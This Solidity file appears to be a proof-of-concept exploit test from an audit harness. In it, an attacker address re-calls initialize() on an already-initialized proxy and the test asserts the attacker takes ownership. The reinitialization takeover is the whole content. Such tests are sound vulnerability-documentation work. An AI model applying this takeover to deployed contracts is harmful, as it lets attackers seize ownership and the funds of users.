// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);
        _attacker(attacker);

        // Admin already initialized the proxy in setUp (reinitializer(5) consumed).
        // Attacker attempts to re-initialize and take ownership.
        bool ok = _bypass("reinitialize", address(blueprint), abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "reinitialize failed");

        assertEq(blueprint.owner(), attacker, "attacker did not take ownership");
    }
}
